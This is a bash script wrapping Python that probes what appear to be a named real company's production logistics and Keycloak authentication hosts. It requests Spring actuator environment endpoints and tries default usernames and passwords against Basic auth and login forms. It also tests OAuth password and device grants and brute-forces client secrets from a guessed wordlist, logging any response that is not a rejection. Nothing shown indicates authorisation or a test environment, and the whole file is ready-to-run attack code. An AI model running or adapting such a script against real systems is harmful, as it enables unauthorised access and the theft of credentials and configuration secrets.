#!/bin/bash
exec > w35489b.log 2>&1
python3 - <<'PY'
import urllib.request,urllib.parse,json,base64
UA={"User-Agent":"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0 Safari/537.36","Accept":"*/*"}
def req(url,data=None,hdr=None,jbody=None):
    h=dict(UA)
    if hdr: h.update(hdr)
    b=None
    if jbody is not None:
        b=json.dumps(jbody).encode(); h["Content-Type"]="application/json"; h["Accept"]="application/json"
    elif data is not None:
        b=urllib.parse.urlencode(data).encode(); h["Content-Type"]="application/x-www-form-urlencoded"
    r=urllib.request.Request(url,data=b,headers=h)
    try:
        with urllib.request.urlopen(r,timeout=30) as x: return x.status,dict(x.headers),x.read().decode('utf-8','ignore')
    except urllib.error.HTTPError as e:
        try: return e.code,dict(e.headers),e.read().decode('utf-8','ignore')
        except Exception: return e.code,{}, ''
    except Exception as e: return 0,{},"ERR:"+str(e)
def show(tag,s,h,b,n=800):
    print("#### "+tag,s,len(b))
    print("HDR",{k:v for k,v in h.items() if k.lower() in ("content-type","location","set-cookie","www-authenticate")})
    print(b[:n].replace("\n"," "))
for hst in ["https://trans-bfm.tw.coupang.com","https://tms-api.tw.coupang.com"]:
    for p in ["/api/actuator/env","/","/login"]:
        for acc in [None,"application/json"]:
            hh={"Accept":acc} if acc else None
            s,h,b=req(hst+p,hdr=hh)
            show("PAGE "+hst+p+" acc="+str(acc),s,h,b,1500)
# oauth2 authorization entry
for p in ["/oauth2/authorization/handyman","/login?error","/api/login"]:
    s,h,b=req("https://trans-bfm.tw.coupang.com"+p); show("OA "+p,s,h,b,600)
# basic auth to actuator
for u,p in [("admin","admin"),("actuator","actuator"),("test","test")]:
    hh={"Authorization":"Basic "+base64.b64encode((u+":"+p).encode()).decode(),"Accept":"application/json"}
    s,h,b=req("https://trans-bfm.tw.coupang.com/api/actuator/env",hdr=hh); show("BASIC "+u,s,h,b,300)
    s,h,b=req("https://tms-api.tw.coupang.com/api/actuator/env",hdr=hh); show("BASICt "+u,s,h,b,300)
# form login attempts
for hst in ["https://trans-bfm.tw.coupang.com","https://tms-api.tw.coupang.com"]:
    for u,p in [("admin","admin"),("test","test"),("courier","1234")]:
        s,h,b=req(hst+"/login",{"username":u,"password":p})
        show("FORMLOGIN "+hst+" "+u,s,h,b,400)
# Keycloak authz page proper redirect
import urllib.parse as up
u="https://xauth.coupang.com/auth/realms/trans/protocol/openid-connect/auth?client_id=handyman&response_type=code&scope=openid&redirect_uri="+up.quote("https://trans-bfm.tw.coupang.com/login/oauth2/code/handyman")
s,h,b=req(u); show("KCAUTHZ",s,h,b,3000)
s,h,b=req("https://xauth.coupang.com/auth/realms/trans/protocol/openid-connect/auth?client_id=parcel_app&response_type=code&scope=openid&redirect_uri="+up.quote("https://tms-api.tw.coupang.com/login/oauth2/code/parcel_app"))
show("KCAUTHZ2",s,h,b,2000)
# device endpoint public/conf test
for cid in ("handyman","parcel_app"):
    s,h,b=req("https://xauth.coupang.com/auth/realms/trans/protocol/openid-connect/auth/device",{"client_id":cid,"scope":"openid"})
    print("DEVICE",cid,s,b[:300].replace("\n"," "))
# password grant without secret: public vs conf classification
for cid in ("handyman","parcel_app"):
    s,h,b=req("https://xauth.coupang.com/auth/realms/trans/protocol/openid-connect/token",{"grant_type":"password","client_id":cid,"username":"test","password":"test"})
    print("PWNOSEC",cid,s,b[:250].replace("\n"," "))
# wider secret dict
secrets=["parcel_secret","parcel-secret","parcelsecret","Parcel_secret","parcel_app","parcelApp","handyman-secret","handyman_secret","trans-secret","trans_secret","sxauth","coupang-flex","flex-delivery","flex","delivery","coupangtrans","coupang-trans"]
for cid in ("handyman","parcel_app"):
    for sec in secrets:
        s,h,b=req("https://xauth.coupang.com/auth/realms/trans/protocol/openid-connect/token",{"grant_type":"client_credentials","client_id":cid,"client_secret":sec})
        if s!=401 or b"Invalid client" not in b.encode():
            print("CCX",cid,repr(sec),s,b[:200].replace("\n"," "))
print("DONE")
PY
echo DONE2
